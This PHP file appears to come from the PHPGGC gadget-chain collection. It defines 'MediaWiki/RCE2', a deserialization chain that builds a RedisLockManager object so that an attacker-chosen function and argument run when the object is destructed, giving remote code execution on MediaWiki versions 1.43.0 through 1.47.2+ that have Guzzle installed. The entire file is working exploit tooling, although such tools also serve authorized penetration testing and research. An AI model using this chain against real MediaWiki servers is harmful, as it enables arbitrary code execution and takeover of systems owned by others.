<?php

namespace GadgetChain\MediaWiki;

class RCE2 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '1.43.0 <= 1.47.2+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Needs guzzlehttp/guzzle 6.x or 7.x, which MediaWiki installs.
    The last step, HandlerStack::resolve(), comes from Guzzle/RCE2 by mir-hossein.';

    public function generate(array $parameters)
    {
        return new \RedisLockManager(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
